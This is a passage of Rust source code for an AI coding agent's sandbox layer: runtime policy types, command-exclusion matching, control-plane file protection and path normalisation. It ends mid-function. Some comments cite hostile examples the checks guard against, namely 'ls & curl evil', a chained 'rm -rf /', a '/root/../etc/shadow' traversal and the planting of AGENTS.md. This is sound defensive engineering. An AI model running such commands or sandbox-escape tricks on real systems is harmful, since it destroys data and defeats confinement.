//! Runtime sandbox configuration and portable policy/backend types.
//!
//! The runtime-config types (`SandboxRuntimeConfig`, `SandboxBackendKind`, …)
//! were extracted from `crates/tui/src/sandbox/runtime.rs`. The portable
//! policy data types (`SandboxPolicy`, `WritableRoot`) and the
//! replaced-world backend seam (`SandboxBackend`, `SandboxTaskPlane` — see
//! [`backend`]) were extracted from `crates/tui/src/sandbox/{policy,backend}.rs` —
//! they carry no platform-coupled state, so they can live here and cross the
//! `Arc<dyn HostServices>` boundary. The command-spec and sandbox-decision
//! types (`CommandSpec`, `ExecEnv`, `SandboxType`, `SandboxDecision`) were
//! extracted from `crates/tui/src/sandbox/{mod,runtime}.rs`; they carry no
//! platform-coupled state and are referenced by the runtime's shell
//! dispatcher. `SandboxManager`, `get_platform_sandbox`,
//! `is_sandbox_available`, and the platform executors (seatbelt / landlock /
//! bwrap / windows) were extracted from
//! `crates/tui/src/sandbox/mod.rs` and the per-platform executor files; they
//! drive OS-level sandboxing via `libc` syscalls and are gated with
//! file-local `#![allow(unsafe_code)]` (matching `child_env`).
//!
//! A hand-rolled seccomp BPF filter module previously lived here but was
//! removed: it had zero call sites (Landlock + bwrap are the actual Linux
//! defenses) and its hand-maintained syscall whitelist was x86_64-only and
//! missing `PR_SET_NO_NEW_PRIVS`/`TSYNC`, so it could never have installed
//! or run correctly. Do not resurrect it without a maintained bindings
//! crate (e.g. libseccomp) and real integration testing.

#[cfg(target_os = "linux")]
use anyhow::Context;
use anyhow::Result;
use serde::{Deserialize, Serialize};
use std::collections::{BTreeSet, HashMap};
use std::path::{Path, PathBuf};
use std::time::Duration;

#[cfg(target_os = "macos")]
pub mod seatbelt;

#[cfg(target_os = "linux")]
pub mod landlock;

#[cfg(target_os = "linux")]
pub mod bwrap;

#[cfg(target_os = "windows")]
pub mod windows;

pub mod backend;

/// Runtime sandbox configuration after merging legacy top-level keys, the
/// `[sandbox]` table, environment overrides, and per-mode policy.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct SandboxRuntimeConfig {
    pub enabled: bool,
    pub fail_if_unavailable: bool,
    pub enabled_platforms: Vec<String>,
    pub excluded_commands: Vec<String>,
    pub auto_allow_bash_if_sandboxed: bool,
    pub prefer_bwrap: bool,
    pub backend: SandboxBackendKind,
    pub filesystem: SandboxFilesystemConfig,
    pub network: SandboxNetworkConfig,
}

impl Default for SandboxRuntimeConfig {
    fn default() -> Self {
        Self {
            enabled: true,
            // Fail-closed by default: a policy that demands confinement must
            // refuse execution when no backend can enforce it, never silently
            // run unconfined. `false` is the documented degraded opt-out.
            fail_if_unavailable: true,
            enabled_platforms: Vec::new(),
            excluded_commands: Vec::new(),
            auto_allow_bash_if_sandboxed: false,
            prefer_bwrap: false,
            backend: SandboxBackendKind::Local,
            filesystem: SandboxFilesystemConfig::default(),
            network: SandboxNetworkConfig::default(),
        }
    }
}

impl SandboxRuntimeConfig {
    #[must_use]
    pub fn platform_enabled(&self) -> bool {
        if self.enabled_platforms.is_empty() {
            return true;
        }
        let current = current_platform();
        self.enabled_platforms
            .iter()
            .any(|platform| platform.trim().eq_ignore_ascii_case(current))
    }

    #[must_use]
    pub fn command_is_excluded(&self, program: &str, command_line: &str) -> bool {
        // Fail closed on operators the segment splitter does not model:
        // such lines fall back to the sandbox instead of running bare
        // because their leading word happened to be excluded. A single
        // `&` covers background jobs (`ls & curl evil`) — but NOT the
        // `&&` chains the splitter does model (stripping them first
        // keeps legitimate all-excluded chains excluded); `2>&1`-style
        // redirects also land here, which is fail-safe: the line simply
        // stays sandboxed. `<(`/`>(` cover process substitution, which
        // runs its inner command without any pipe character.
        let unpaired_ampersand = command_line.replace("&&", "").contains('&');
        if command_line.contains(['|', '`'])
            || command_line.contains("$(")
            || command_line.contains("<(")
            || command_line.contains(">(")
            || unpaired_ampersand
        {
            return false;
        }
        let segments = crate::command_safety::split_command_segments(command_line);
        if segments.len() <= 1 {
            return self.entry_excludes(program, command_line);
        }
        // A chained line is excluded only when every top-level segment is:
        // excluding `ls` must not unsandbox the `rm -rf /` behind `ls &&`.
        segments.iter().all(|segment| {
            let segment_program = segment.split_whitespace().next().unwrap_or("");
            self.entry_excludes(segment_program, segment)
        })
    }

    /// Whether any exclusion entry matches a single-segment command (exact
    /// program or word-anchored prefix).
    fn entry_excludes(&self, program: &str, command_line: &str) -> bool {
        self.excluded_commands.iter().any(|entry| {
            let trimmed = entry.trim();
            // Word-anchored match only: a bare string prefix would let
            // excluding "ls" also exclude "lsof" (and run it unsandboxed).
            !trimmed.is_empty()
                && (trimmed.eq_ignore_ascii_case(program)
                    || is_word_anchored_prefix(trimmed, command_line))
        })
    }
}

/// Whether every whitespace-separated word of `pattern` matches the leading
/// words of `command_line` (case-insensitive). Multi-word patterns must match
/// whole words, so "git push" matches "git push origin" but never "git pushx".
fn is_word_anchored_prefix(pattern: &str, command_line: &str) -> bool {
    let mut pattern_words = pattern.split_whitespace();
    let mut line_words = command_line.split_whitespace();
    pattern_words.all(|p| line_words.next().is_some_and(|c| c.eq_ignore_ascii_case(p)))
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize, Default)]
pub struct SandboxFilesystemConfig {
    pub mode: Option<String>,
    pub writable_roots: Vec<PathBuf>,
    pub allow_read: Vec<PathBuf>,
    pub deny_read: Vec<PathBuf>,
    pub allow_write: Vec<PathBuf>,
    pub deny_write: Vec<PathBuf>,
    pub exclude_tmpdir: Option<bool>,
    pub exclude_slash_tmp: Option<bool>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize, Default)]
pub struct SandboxNetworkConfig {
    pub enabled: Option<bool>,
    pub allow_managed_domains_only: bool,
    pub allow: Vec<String>,
    pub deny: Vec<String>,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize, Default)]
#[serde(rename_all = "kebab-case")]
pub enum SandboxBackendKind {
    /// No replaced-world backend: commands run locally, confined (when a
    /// policy demands it) by the OS plane.
    #[default]
    Local,
    /// A configured [`SandboxBackend`] replaces local execution entirely.
    External(backend::SandboxKind),
}

impl SandboxBackendKind {
    #[must_use]
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Local => "local",
            Self::External(kind) => kind.as_str(),
        }
    }
}

#[must_use]
pub fn current_platform() -> &'static str {
    #[cfg(target_os = "macos")]
    {
        "macos"
    }
    #[cfg(target_os = "linux")]
    {
        "linux"
    }
    #[cfg(target_os = "windows")]
    {
        "windows"
    }
    #[cfg(not(any(target_os = "macos", target_os = "linux", target_os = "windows")))]
    {
        "unknown"
    }
}

#[must_use]
pub fn managed_domains() -> BTreeSet<String> {
    [
        "api.deepseek.com",
        "chat.deepseek.com",
        "deepseek.com",
        "api.anthropic.com",
        "api.openai.com",
        "openrouter.ai",
        "api.tavily.com",
        "api.bochaai.com",
        "metaso.cn",
        "www.googleapis.com",
        "github.com",
        "raw.githubusercontent.com",
    ]
    .into_iter()
    .map(str::to_string)
    .collect()
}

#[must_use]
pub fn is_managed_domain(host: &str) -> bool {
    let host = host.trim().trim_end_matches('.').to_ascii_lowercase();
    managed_domains()
        .iter()
        .any(|domain| host == *domain || host.ends_with(&format!(".{domain}")))
}

// ---------------------------------------------------------------------------
// Portable sandbox policy types (extracted from tui sandbox/policy.rs)
// ---------------------------------------------------------------------------

/// Determines execution restrictions for shell commands.
///
/// The sandbox policy controls filesystem access, network access, and other
/// system resources for executed commands. Choose the most restrictive policy
/// that still allows your command to function.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "type", rename_all = "kebab-case")]
pub enum SandboxPolicy {
    /// No restrictions whatsoever. Use with extreme caution.
    #[serde(rename = "danger-full-access")]
    DangerFullAccess,
    /// Read-only access to the entire filesystem.
    #[serde(rename = "read-only")]
    ReadOnly,
    /// Indicates the process is already running in an external sandbox.
    #[serde(rename = "external-sandbox")]
    ExternalSandbox {
        /// Whether network access is allowed in the external sandbox.
        #[serde(default)]
        network_access: bool,
    },
    /// Read-only filesystem access plus write access to specified directories.
    ///
    /// Known limitation: the system temp dirs (`/tmp` and `TMPDIR`) are
    /// excluded from the writable roots by default; a policy that wants them
    /// writable must be constructed (or configured) with the corresponding
    /// exclude flag set to `false` explicitly.
    #[serde(rename = "workspace-write")]
    WorkspaceWrite {
        /// Additional directories where writes are allowed.
        #[serde(default, skip_serializing_if = "Vec::is_empty")]
        writable_roots: Vec<PathBuf>,
        /// Whether outbound network connections are permitted.
        #[serde(default)]
        network_access: bool,
        /// Exclude TMPDIR from writable paths (default: true).
        #[serde(default = "default_exclude_temp_dirs")]
        exclude_tmpdir: bool,
        /// Exclude /tmp from writable paths (default: true).
        #[serde(default = "default_exclude_temp_dirs")]
        exclude_slash_tmp: bool,
    },
}

/// Temp dirs are excluded unless a policy explicitly includes them.
fn default_exclude_temp_dirs() -> bool {
    true
}

impl Default for SandboxPolicy {
    /// Returns the default policy: workspace-write with no extra roots, no
    /// network, and no temp-dir writes.
    fn default() -> Self {
        SandboxPolicy::WorkspaceWrite {
            writable_roots: vec![],
            network_access: false,
            exclude_tmpdir: true,
            exclude_slash_tmp: true,
        }
    }
}

impl SandboxPolicy {
    /// Stable policy name for metadata and backend requests.
    #[must_use]
    pub fn name(&self) -> &'static str {
        match self {
            SandboxPolicy::DangerFullAccess => "danger-full-access",
            SandboxPolicy::ReadOnly => "read-only",
            SandboxPolicy::ExternalSandbox { .. } => "external-sandbox",
            SandboxPolicy::WorkspaceWrite { .. } => "workspace-write",
        }
    }

    /// Create a workspace-write policy with network access enabled.
    pub fn workspace_with_network() -> Self {
        SandboxPolicy::WorkspaceWrite {
            writable_roots: vec![],
            network_access: true,
            exclude_tmpdir: true,
            exclude_slash_tmp: true,
        }
    }

    /// Create a workspace-write policy with additional writable directories.
    pub fn workspace_with_roots(roots: Vec<PathBuf>, network: bool) -> Self {
        SandboxPolicy::WorkspaceWrite {
            writable_roots: roots,
            network_access: network,
            exclude_tmpdir: true,
            exclude_slash_tmp: true,
        }
    }

    /// Returns true if the policy allows reading any file on the filesystem.
    pub fn has_full_disk_read_access() -> bool {
        // All current policies allow full disk read access
        true
    }

    /// Returns true if the policy allows writing to any file on the filesystem.
    pub fn has_full_disk_write_access(&self) -> bool {
        matches!(
            self,
            SandboxPolicy::DangerFullAccess | SandboxPolicy::ExternalSandbox { .. }
        )
    }

    /// Returns true if the policy allows outbound network connections.
    pub fn has_network_access(&self) -> bool {
        match self {
            SandboxPolicy::DangerFullAccess => true,
            SandboxPolicy::ReadOnly => false,
            SandboxPolicy::ExternalSandbox { network_access }
            | SandboxPolicy::WorkspaceWrite { network_access, .. } => *network_access,
        }
    }

    /// Returns true if the sandbox should be applied (not bypassed).
    pub fn should_sandbox(&self) -> bool {
        !matches!(
            self,
            SandboxPolicy::DangerFullAccess | SandboxPolicy::ExternalSandbox { .. }
        )
    }

    /// Whether `self` is strictly wider than `other`: it grants everything
    /// `other` grants, never less, plus at least one more capability.
    ///
    /// This is the lattice the one-shot sandbox-elevation approval moves
    /// along — the registry's override wire-in (fed by the approval gate's
    /// `RetryWithPolicy` decision) rejects any override that is not a
    /// strict widening of the baseline. `ExternalSandbox` is deliberately
    /// not comparable (it delegates confinement to an outer sandbox rather
    /// than widening local access), and nothing is wider than
    /// `DangerFullAccess`.
    #[must_use]
    pub fn is_strict_widening_of(&self, other: &SandboxPolicy) -> bool {
        match (self, other) {
            // ExternalSandbox is excluded from every combination first: it
            // delegates confinement to an outer sandbox and is not a rung
            // on the local escalation ladder.
            (SandboxPolicy::ExternalSandbox { .. }, _)
            | (_, SandboxPolicy::ExternalSandbox { .. }) => false,
            (SandboxPolicy::DangerFullAccess, SandboxPolicy::DangerFullAccess) => false,
            (SandboxPolicy::DangerFullAccess, _) => true,
            (_, SandboxPolicy::DangerFullAccess) => false,
            (SandboxPolicy::WorkspaceWrite { .. }, SandboxPolicy::ReadOnly) => true,
            (SandboxPolicy::ReadOnly, _) => false,
            (
                SandboxPolicy::WorkspaceWrite {
                    writable_roots: new_roots,
                    network_access: new_net,
                    exclude_tmpdir: new_tmp,
                    exclude_slash_tmp: new_slash,
                },
                SandboxPolicy::WorkspaceWrite {
                    writable_roots: old_roots,
                    network_access: old_net,
                    exclude_tmpdir: old_tmp,
                    exclude_slash_tmp: old_slash,
                },
            ) => {
                // Never narrower in any dimension: writable roots only
                // added, network only granted, temp-dir exclude flags
                // (true = temp stays read-only) only cleared …
                let roots_superset = old_roots.iter().all(|r| new_roots.contains(r));
                let network_ok = *new_net || !*old_net;
                let tmp_ok = !*new_tmp || *old_tmp;
                let slash_ok = !*new_slash || *old_slash;
                // … and strictly wider in at least one.
                let strictly = new_roots.len() > old_roots.len()
                    || (*new_net && !*old_net)
                    || (*old_tmp && !*new_tmp)
                    || (*old_slash && !*new_slash);
                roots_superset && network_ok && tmp_ok && slash_ok && strictly
            }
        }
    }

    /// Get the list of writable roots for this policy.
    ///
    /// This includes:
    /// - The current working directory
    /// - Any explicitly specified `writable_roots`
    /// - /tmp and TMPDIR, only when the policy explicitly includes them
    ///   (the corresponding exclude flag is `false`)
    ///
    /// For policies with full write access, returns an empty vec since
    /// there's no need to enumerate specific paths.
    pub fn get_writable_roots(&self, cwd: &Path) -> Vec<WritableRoot> {
        match self {
            // Full write access or read-only - no enumeration needed
            SandboxPolicy::DangerFullAccess
            | SandboxPolicy::ExternalSandbox { .. }
            | SandboxPolicy::ReadOnly => vec![],

            // Workspace write - enumerate all writable paths
            SandboxPolicy::WorkspaceWrite {
                writable_roots,
                exclude_tmpdir,
                exclude_slash_tmp,
                ..
            } => {
                // Normalize every root with the same helper the containment
                // check normalizes its query path with: a non-canonical or
                // symlinked config root (`~/proj`, `/tmp` → `/private/tmp`
                // on macOS) would never match the canonical query, and the
                // read-only control-plane subpaths joined onto it would
                // fail their starts_with check — silently fail-open.
                let mut roots: Vec<PathBuf> = writable_roots
                    .iter()
                    .map(|root| normalize_for_containment(root))
                    .collect();

                // Add the current working directory
                if let Ok(canonical_cwd) = cwd.canonicalize() {
                    roots.push(canonical_cwd);
                } else {
                    // Same normalization as the config roots: the raw
                    // fallback would not match canonical query paths.
                    roots.push(normalize_for_containment(cwd));
                }

                // Add /tmp unless excluded
                if !exclude_slash_tmp && let Ok(tmp) = Path::new("/tmp").canonicalize() {
                    roots.push(tmp);
                }

                // Add TMPDIR unless excluded
                if !exclude_tmpdir
                    && let Ok(tmpdir) = std::env::var("TMPDIR")
                    && let Ok(canonical) = Path::new(&tmpdir).canonicalize()
                {
                    roots.push(canonical);
                }

                // Convert to WritableRoot with read-only subpaths
                roots
                    .into_iter()
                    .map(|root| {
                        let read_only_subpaths = protected_control_plane_subpaths(&root);

                        WritableRoot {
                            root,
                            read_only_subpaths,
                        }
                    })
                    .collect()
            }
        }
    }
}

/// Agent control plane inside a workspace: the directories and files that
/// decide what a later session is told or allowed.
/// [`protected_control_plane_subpaths`] lists them at the workspace root for
/// the sandbox; [`is_agent_control_plane`] reads the same names for the
/// approval gate.
pub const CONTROL_PLANE_DIRS: &[&str] =
    &[".codesmith", ".claude", ".opencode", ".cursor", "skills"];
pub const CONTROL_PLANE_NESTED_DIRS: &[&[&str]] = &[&[".agents", "skills"]];
pub const CONTROL_PLANE_FILES: &[&[&str]] = &[
    &[".codesmith", "config.toml"],
    &[".deepseek", "config.toml"],
    &[".deepseek", "mcp.json"],
    &[".codesmith", "mcp.json"],
    &["CLAUDE.md"],
    &["AGENTS.md"],
    &[".cursorrules"],
];

fn protected_control_plane_subpaths(root: &Path) -> Vec<PathBuf> {
    // Listed whether or not they exist yet. Seatbelt's
    // `require-not (subpath …)` also denies creating a missing one — gating
    // on `exists()` let a sandboxed command plant the next session's
    // `AGENTS.md`. Backends that must mount the path (bwrap, containers)
    // skip the ones that do not exist.
    let mut protected = Vec::new();
    for name in CONTROL_PLANE_DIRS {
        protected.push(root.join(name));
    }
    for parts in CONTROL_PLANE_NESTED_DIRS {
        protected.push(
            parts
                .iter()
                .fold(root.to_path_buf(), |acc, part| acc.join(part)),
        );
    }
    for parts in CONTROL_PLANE_FILES {
        protected.push(
            parts
                .iter()
                .fold(root.to_path_buf(), |acc, part| acc.join(part)),
        );
    }
    protected
}

/// Whether a write to `relative` — a path under the session's project root —
/// is agent control plane for the approval gate: any entry above, read at any
/// depth (a nested `AGENTS.md` or `.claude/skills/` instructs the session that
/// runs there), plus `.git`, whose hooks and `config` run code at the user's
/// next git command. Such a write keeps its prompt wherever workspace writes
/// would otherwise run unprompted.
///
/// Known limitation: a name match — a project source directory called
/// `skills` reads as control plane and keeps the prompt too.
///
/// Names compare ASCII-case-insensitively: on a case-folding filesystem
/// `agents.md` is `AGENTS.md`, so every spelling of a control-plane name
/// reads as control plane — a case-sensitive host only keeps the prompt for a
/// look-alike it could have written unprompted.
pub fn is_agent_control_plane(relative: &Path) -> bool {
    let parts: Vec<String> = relative
        .components()
        .map(|component| component.as_os_str().to_string_lossy().to_ascii_lowercase())
        .collect();
    let runs_through = |chain: &[&str]| {
        parts.windows(chain.len()).any(|window| {
            window
                .iter()
                .map(String::as_str)
                .eq(chain.iter().map(|name| name.to_ascii_lowercase()))
        })
    };
    runs_through(&[".git"])
        || CONTROL_PLANE_DIRS.iter().any(|name| runs_through(&[*name]))
        || CONTROL_PLANE_NESTED_DIRS
            .iter()
            .any(|chain| runs_through(chain))
        || CONTROL_PLANE_FILES.iter().any(|chain| runs_through(chain))
}

/// A directory tree where writes are allowed, with optional read-only subpaths.
///
/// This allows fine-grained control like "allow writes to /project but not /project/.deepseek".
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct WritableRoot {
    /// The root directory where writes are allowed.
    pub root: PathBuf,
    /// Subdirectories within root that should remain read-only.
    pub read_only_subpaths: Vec<PathBuf>,
}

impl WritableRoot {
    /// Create a new writable root with no read-only exceptions.
    pub fn new(root: PathBuf) -> Self {
        Self {
            root,
            read_only_subpaths: vec![],
        }
    }

    /// Create a writable root with specific read-only subpaths.
    pub fn with_exceptions(root: PathBuf, read_only: Vec<PathBuf>) -> Self {
        Self {
            root,
            read_only_subpaths: read_only,
        }
    }

    /// Check if a path is writable under this root.
    ///
    /// Returns true if the path is under the root and not under any read-only subpath.
    pub fn is_path_writable(&self, path: &Path) -> bool {
        // Normalize before comparing: the component-prefix check alone would
        // let `/root/../etc/shadow` count as "under" `/root`.
        let normalized = normalize_for_containment(path);
        if !normalized.starts_with(&self.root) {
            return false;
        }

        // Must not be under any read-only subpath
        for subpath in &self.read_only_subpaths {
            if normalized.starts_with(subpath) {
                return false;
            }
        }

        true
    }
}

/// Resolve `path` for containment checks: canonicalize it when it exists,
/// otherwise canonicalize the deepest existing ancestor and re-join the
/// remaining tail. Falls back to the input unchanged when nothing along the
/// path exists, which keeps lexical comparisons (and the mismatch visible)
/// rather than silently passing or failing. Shared with the seatbelt
/// backend, whose SBPL `subpath` filters match kernel-resolved vnode paths
/// and would silently deny every write to a raw-spelled root.
pub(crate) fn normalize_for_containment(path: &Path) -> PathBuf {
    if let Ok(canonical) = path.canonicalize() {
        return canonical;
    }
    let mut current = path.to_path_buf();
    let mut tail: Vec<std::ffi::OsString> = Vec::new();
    while let Some(parent) = current.parent() {
        if parent == current {
            break;
        }
        if let Ok(canonical_parent) = current.canonicalize() {
            let mut resolved = canonical_parent;
            for part in tail.iter().rev() {
                resolved.push(part);
            }
            return resolved;
        }
        if let Some(name) = current.file_name() {
            tail.push(name.to_os_string());
        }
        current = parent.to_path_buf();
    }
    path.to_path_buf()
}

// ---------------------------------------------------------------------------
// Portable sandbox backend types — see `backend.rs` (the replaced-world seam:
// one trait family for containers, microVMs, and remote execution services).
// ---------------------------------------------------------------------------

pub use backend::{
    FsIsolation, NetworkControl, SandboxBackend, SandboxBackendCapabilities, SandboxExecRequest,
    SandboxKind, SandboxOutput, SandboxTaskPlane, SandboxTaskSpawn, SandboxTaskStatus,
};

// ---------------------------------------------------------------------------
// Command spec, execution env, and sandbox decision
// (extracted from tui sandbox/{mod,runtime}.rs)
// ---------------------------------------------------------------------------

/// Specification for a command to be executed, potentially within a sandbox.
///
/// This struct captures all the information needed to execute a command:
/// the program and arguments, working directory, environment variables,
/// timeout, and sandbox policy.
#[derive(Debug, Clone)]
pub struct CommandSpec {
    /// The program to execute (e.g., "sh", "python", "cargo").
    pub program: String,

    /// Arguments to pass to the program.
    pub args: Vec<String>,

    /// Working directory for the command.
    pub cwd: PathBuf,

    /// Additional environment variables to set.
    pub env: HashMap<String, String>,

    /// Maximum execution time before the command is killed.
    pub timeout: Duration,

    /// Sandbox policy controlling resource access.
    pub sandbox_policy: SandboxPolicy,

    /// Optional justification for why this command needs to run.
    /// Used for logging and audit purposes.
    pub justification: Option<String>,
}

impl CommandSpec {
    /// Create a `CommandSpec` for running a shell command via the platform shell.
    pub fn shell(command: &str, cwd: PathBuf, timeout: Duration) -> Self {
        let dispatcher = crate::shell_dispatcher::global_dispatcher();

        #[cfg(windows)]
        let (program, args) = {
            // Force UTF-8 output. cmd.exe uses chcp; PowerShell sets the
            // console output encoding directly. See issue #982.
            let kind = dispatcher.kind();
            let cmd = if matches!(
                kind,
                crate::shell_dispatcher::ShellKind::Pwsh
                    | crate::shell_dispatcher::ShellKind::WindowsPowerShell
            ) {
                format!("[Console]::OutputEncoding = [System.Text.Encoding]::UTF8; {command}")
            } else if matches!(kind, crate::shell_dispatcher::ShellKind::Cmd) {
                format!("chcp 65001 >NUL & {command}")
            } else {
                command.to_string()
            };
            dispatcher.build_command_parts(&cmd)
        };
        #[cfg(not(windows))]
        let (program, args) = dispatcher.build_command_parts(command);

        Self {
            program,
            args,
            cwd,
            env: HashMap::new(),
            timeout,
            sandbox_policy: SandboxPolicy::default(),
            justification: None,
        }
    }

    /// Create a `CommandSpec` for running a program directly.
    pub fn program(program: &str, args: Vec<String>, cwd: PathBuf, timeout: Duration) -> Self {
        Self {
            program: program.to_string(),
            args,
            cwd,
            env: HashMap::new(),
            timeout,
            sandbox_policy: SandboxPolicy::default(),
            justification: None,
        }
    }

    /// Set the sandbox policy for this command.
    pub fn with_policy(mut self, policy: SandboxPolicy) -> Self {
        self.sandbox_policy = policy;
        self
    }

    /// Add environment variables for this command.
    pub fn with_env(mut self, env: HashMap<String, String>) -> Self {
        self.env = env;
        self
    }

    /// Add a single environment variable.
    pub fn with_env_var(mut self, key: &str, value: &str) -> Self {
        self.env.insert(key.to_string(), value.to_string());
        self
    }

    /// Set a justification for this command (for logging/audit).
    pub fn with_justification(mut self, justification: &str) -> Self {
        self.justification = Some(justification.to_string());
        self
    }

    /// Get the original command as a single string (for display).
    pub fn display_command(&self) -> String {
        if self.args.len() == 2
            && self.args[0] == "-c"
            && matches!(
                self.program.as_str(),
                "sh" | "bash" | "/bin/sh" | "/bin/bash" | "/usr/bin/sh" | "/usr/bin/bash"
            )
        {
            // For shell commands, show the actual command
            self.args[1].clone()
        } else if self.args.len() == 2
            && self.args[0] == "-c"
            && !self.program.eq_ignore_ascii_case("cmd")
            && !self.program.eq_ignore_ascii_case("pwsh")
            && !self.program.eq_ignore_ascii_case("pwsh.exe")
            && !self.program.eq_ignore_ascii_case("powershell")
            && !self.program.eq_ignore_ascii_case("powershell.exe")
        {
            self.args[1].clone()
        } else if self.program.eq_ignore_ascii_case("cmd")
            && self.args.len() == 2
            && self.args[0].eq_ignore_ascii_case("/C")
        {
            // Strip the `chcp 65001 >NUL & ` prefix we add on Windows for
            // UTF-8 output (issue #982).
            let raw = &self.args[1];
            raw.strip_prefix("chcp 65001 >NUL & ")
                .unwrap_or(raw)
                .to_string()
        } else if {
            let program = self.program.to_ascii_lowercase();
            program == "pwsh"
                || program == "pwsh.exe"
                || program == "powershell"
                || program == "powershell.exe"
        } && self.args.len() >= 3
            && self.args[0].eq_ignore_ascii_case("-NoProfile")
            && self.args[1].eq_ignore_ascii_case("-Command")
        {
            // Strip the PowerShell encoding prefix.
            let raw = &self.args[2];
            raw.strip_prefix("[Console]::OutputEncoding = [System.Text.Encoding]::UTF8; ")
                .unwrap_or(raw)
                .to_string()
        } else {
            // For other commands, join program and args
            let mut parts = vec![self.program.clone()];
            parts.extend(self.args.clone());
            parts.join(" ")
        }
    }
}

/// The type of sandbox being used for execution.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
pub enum SandboxType {
    /// No sandboxing - command runs with full permissions.
    #[default]
    None,

    /// macOS Seatbelt (sandbox-exec) sandboxing.
    #[cfg(target_os = "macos")]
    MacosSeatbelt,

    /// Linux Landlock sandboxing (kernel 5.13+).
    #[cfg(target_os = "linux")]
    LinuxLandlock,

    /// Linux Bubblewrap mount namespace sandboxing.
    #[cfg(target_os = "linux")]
    LinuxBwrap,

    /// Windows process-containment helper.
    ///
    /// Not advertised until a helper enforces Job Object cleanup. This does
    /// not imply filesystem, network, registry, or AppContainer isolation.
    #[cfg(target_os = "windows")]
    Windows,
}

impl std::fmt::Display for SandboxType {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            SandboxType::None => write!(f, "none"),
            #[cfg(target_os = "macos")]
            SandboxType::MacosSeatbelt => write!(f, "macos-seatbelt"),
            #[cfg(target_os = "linux")]
            SandboxType::LinuxLandlock => write!(f, "linux-landlock"),
            #[cfg(target_os = "linux")]
            SandboxType::LinuxBwrap => write!(f, "linux-bwrap"),
            #[cfg(target_os = "windows")]
            SandboxType::Windows => write!(f, "windows-sandbox"),
        }
    }
}

impl SandboxType {
    /// Whether this backend actually confines a locally spawned child today.
    ///
    /// `Windows` has no helper at all (`windows::is_available()` is false),
    /// so it counts the same as `None` — callers deciding whether to proceed
    /// must treat it accordingly.
    #[must_use]
    pub fn enforces_isolation(self) -> bool {
        match self {
            SandboxType::None => false,
            #[cfg(target_os = "macos")]
            SandboxType::MacosSeatbelt => true,
            #[cfg(target_os = "linux")]
            SandboxType::LinuxBwrap => true,
            #[cfg(target_os = "linux")]
            SandboxType::LinuxLandlock => true,
            #[cfg(target_os = "windows")]
            SandboxType::Windows => false,
        }
    }
}

/// The execution environment after sandbox transformation.
///
/// This contains the actual command to run (which may include sandbox wrapper
/// commands) and all necessary environment configuration.
#[derive(Debug)]
pub struct ExecEnv {
    /// The full command to execute (may include sandbox wrapper).
    pub command: Vec<String>,

    /// Working directory for execution.
    pub cwd: PathBuf,

    /// Environment variables to set.
    pub env: HashMap<String, String>,

    /// Timeout for the command.
    pub timeout: Duration,

    /// The type of sandbox being used.
    pub sandbox_type: SandboxType,

    /// The original policy (for reference).
    pub policy: SandboxPolicy,

    /// Prepared Landlock ruleset for Linux spawns: created and fully
    /// populated with rules in the parent at `prepare` time, applied only
    /// between fork and exec by the kernel crate's `install_sandbox_preexec`
    /// (`codesmith-agent-runtime::shell_manager`). `None` when this
    /// environment is not Landlock-confined.
    #[cfg(target_os = "linux")]
    pub landlock: Option<std::sync::Arc<landlock::LandlockSandbox>>,
}

impl ExecEnv {
    /// Get the program to execute (first element of command).
    pub fn program(&self) -> &str {
        self.command
            .first()
            .map_or("sh", std::string::String::as_str)
    }

    /// Get the arguments (all elements after the first).
    pub fn args(&self) -> &[String] {
        if self.command.len() > 1 {
            &self.command[1..]
        } else {
            &[]
        }
    }

    /// Check if this execution is sandboxed.
    pub fn is_sandboxed(&self) -> bool {
        !matches!(self.sandbox_type, SandboxType::None)
    }
}

/// The outcome of a sandbox decision for a command.
///
/// Captures whether sandboxing was requested/effective, the backend selected,
/// and whether execution may proceed (fail-closed vs. fallback).
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct SandboxDecision {
    pub sandbox_requested: bool,
    pub sandbox_effective: bool,
    pub sandbox_policy: String,
    pub sandbox_backend: Option<String>,
    pub sandbox_unavailable_reason: Option<String>,
    pub sandbox_fallback_allowed: bool,
    pub sandbox_excluded_command: Option<String>,
    pub sandbox_fail_closed: bool,
}

impl SandboxDecision {
    #[must_use]
    pub fn unsandboxed(policy: &SandboxPolicy) -> Self {
        Self {
            sandbox_requested: false,
            sandbox_effective: false,
            sandbox_policy: policy.name().to_string(),
            sandbox_backend: None,
            sandbox_unavailable_reason: None,
            sandbox_fallback_allowed: false,
            sandbox_excluded_command: None,
            sandbox_fail_closed: false,
        }
    }

    #[must_use]
    pub fn enforcing(policy: &SandboxPolicy, backend: SandboxType) -> Self {
        Self {
            sandbox_requested: true,
            sandbox_effective: true,
            sandbox_policy: policy.name().to_string(),
            sandbox_backend: Some(backend.to_string()),
            sandbox_unavailable_reason: None,
            sandbox_fallback_allowed: false,
            sandbox_excluded_command: None,
            sandbox_fail_closed: false,
        }
    }

    /// Enforcing decision credited to a replaced-world backend: confinement
    /// is the backend's own policy compilation, so the stamp is its id.
    #[must_use]
    pub fn enforcing_backend(policy: &SandboxPolicy, backend_id: &str) -> Self {
        Self {
            sandbox_requested: true,
            sandbox_effective: true,
            sandbox_policy: policy.name().to_string(),
            sandbox_backend: Some(backend_id.to_string()),
            sandbox_unavailable_reason: None,
            sandbox_fallback_allowed: false,
            sandbox_excluded_command: None,
            sandbox_fail_closed: false,
        }
    }

    #[must_use]
    pub fn unavailable(
        policy: &SandboxPolicy,
        reason: impl Into<String>,
        fail_closed: bool,
    ) -> Self {
        Self {
            sandbox_requested: true,
            sandbox_effective: false,
            sandbox_policy: policy.name().to_string(),
            sandbox_backend: None,
            sandbox_unavailable_reason: Some(reason.into()),
            sandbox_fallback_allowed: !fail_closed,
            sandbox_excluded_command: None,
            sandbox_fail_closed: fail_closed,
        }
    }

    #[must_use]
    pub fn disabled(policy: &SandboxPolicy, reason: impl Into<String>) -> Self {
        Self {
            sandbox_requested: true,
            sandbox_effective: false,
            sandbox_policy: policy.name().to_string(),
